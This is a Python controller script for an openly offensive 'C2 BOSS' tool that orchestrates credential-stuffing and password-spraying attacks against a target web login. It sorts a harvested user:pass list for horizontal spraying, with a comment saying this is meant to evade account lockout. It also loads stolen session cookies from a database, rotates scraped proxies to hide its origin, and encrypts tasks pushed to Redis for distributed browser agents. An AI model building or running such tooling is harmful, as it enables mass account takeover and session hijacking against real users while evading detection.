import os
import sys
import json
import asyncio
import psycopg2
import requests

# --- 1. INDUSTRIAL PATH FIX ---
# Ensures the Boss can see the 'utils' folder even when run from 'controller/'
current_dir = os.path.dirname(os.path.abspath(__file__))
root_dir = os.path.abspath(os.path.join(current_dir, ".."))
if root_dir not in sys.path:
    sys.path.insert(0, root_dir)

from utils.queue_mgr import QueueManager
from utils.security import CryptoManager
from utils.proxy_mgr import AutonomousProxyMgr

# --- 2. MISSION CONFIGURATION ---
# The sequence of attack methods the Agent will attempt autonomously.
# 1. Hijack (Ghost) -> 2. Browser (Human) -> 3. Protocol (Fast)
ATTACK_SEQUENCE = ['stealth_browser']
ATTACK_MODE = "HORIZONTAL"

# Internal Data Paths
CONFIG_PATH = os.path.join(root_dir, 'config', 'attack_config.json')
CREDS_PATH = os.path.join(root_dir, 'config', 'credentials.txt')
SESSION_JSON_PATH = os.path.join(root_dir, 'config', 'captured_sessions.json')

def validate_environment():
    """
    Industrial Pre-Flight Check.
    Ensures that the engine has its blueprint and ammo before wasting resources.
    """
    print("\n" + "="*60)
    print("      C2 BOSS v6.3: MISSION VALIDATION")
    print("="*60)

    # Check for Target Blueprint (Created by analyzer.py)
    if not os.path.exists(CONFIG_PATH):
        print("[-] FAILED: Target Blueprint (attack_config.json) missing.")
        print("[!] ACTION: Run 'python3 controller/analyzer.py' first.")
        return False
    
    # Check for Credential Ammo (The password list)
    if not os.path.exists(CREDS_PATH) or os.stat(CREDS_PATH).st_size == 0:
        print("[-] FAILED: Credentials list (credentials.txt) is missing or empty.")
        print("[!] ACTION: Populate config/credentials.txt with user:pass pairs.")
        return False

    print("[+] Environment Integrity: VERIFIED")
    return True

def pull_db_sessions():
    """
    Industrial Vault Access:
    Pulls autonomously harvested sessions from the Postgres Database.
    """
    sessions = []
    try:
        # Connect to the database we set up in Pillar 3
        conn = psycopg2.connect(host="localhost", database="postgres", user=os.getlogin())
        cur = conn.cursor()
        cur.execute("SELECT username, cookie_data FROM harvested_sessions")
        rows = cur.fetchall()
        for r in rows:
            sessions.append({"user_email": r[0], "cookies": r[1]})
        cur.close()
        conn.close()
        if sessions:
            print(f"[+] Vault: Loaded {len(sessions)} autonomous sessions from DB.")
    except Exception:
        # If table doesn't exist yet, we just skip it silently
        pass 
    return sessions

async def start_c2_orchestration():
    # 1. RUN SAFETY GATE
    if not validate_environment():
        return

    # Initialize Infrastructure Managers
    try:
        qm = QueueManager()
        cm = CryptoManager() 
    except Exception as e:
        print(f"[-] Infrastructure Error: {e}")
        return
    
    # 2. PURE AUTONOMOUS PROXY HARVEST
    # Scavenges fresh IPs from the web so we never need a hardcoded file.
    pm = AutonomousProxyMgr()
    gold_proxies = await pm.rebuild_pool()

    # 3. LOAD TARGET CONFIG
    with open(CONFIG_PATH, 'r') as f:
        config = json.load(f)
    
    # Inject fresh proxies into the blueprint for the agents
    config['proxies'] = gold_proxies or []

    # 4. LOAD AMMO (Credentials)
    with open(CREDS_PATH, 'r') as f:
        creds_list = [line.strip().split(':') for line in f if ':' in line]
    
    if ATTACK_MODE == "HORIZONTAL": 
        # Strategy: Try 1 password across many users to bypass lockout thresholds
        creds_list.sort(key=lambda x: x[1])

    # 5. LOAD SESSIONS (Manual JSON + Autonomous DB Vault)
    json_sessions = []
    if os.path.exists(SESSION_JSON_PATH):
        try:
            with open(SESSION_JSON_PATH, 'r') as f:
                json_sessions = json.load(f)
                print(f"[+] Local: Loaded {len(json_sessions)} manual sessions from JSON.")
        except Exception:
            pass
    
    db_sessions = pull_db_sessions()
    combined_sessions = (json_sessions or []) + (db_sessions or [])

    print(f"[*] Total Assets: {len(config['proxies'])} Proxies | {len(combined_sessions)} Session Tokens")
    print(f"[*] Orchestrating mission for {len(creds_list)} targets.")

    # 6. DISTRIBUTE ENCRYPTED OBJECTIVES
    # We chunk by 5 to keep the distributed workload balanced
    chunk_size = 1
    task_count = 0
    
    for i in range(0, len(creds_list), chunk_size):
        chunk = creds_list[i:i + chunk_size]
        
        # Package the global objective
        objective = {
            'sequence': ATTACK_SEQUENCE,
            'config': config,
            'credentials': chunk,
            'sessions': combined_sessions 
        }
        
        # Encrypt the mission data (OPSEC: AES-128)
        try:
            encrypted_mission = cm.encrypt_data(json.dumps(objective))
            # Push to the Redis Global Queue
            qm.r.lpush(qm.queue_name, encrypted_mission)
            task_count += 1
        except Exception as e:
            print(f"[-] Encryption Error on chunk {task_count}: {e}")

    print("-" * 60)
    print(f"[+] Orchestration Successful. {task_count} missions pushed to Redis.")
    print(f"[*] Target Endpoint: {config.get('target_url')}")
    print("="*60 + "\n")

if __name__ == "__main__":
    try:
        asyncio.run(start_c2_orchestration())
    except KeyboardInterrupt:
        print("\n[!] Boss process terminated by user.")
    except Exception as e:
        print(f"\n[CRITICAL ERROR] Boss Crashed: {e}")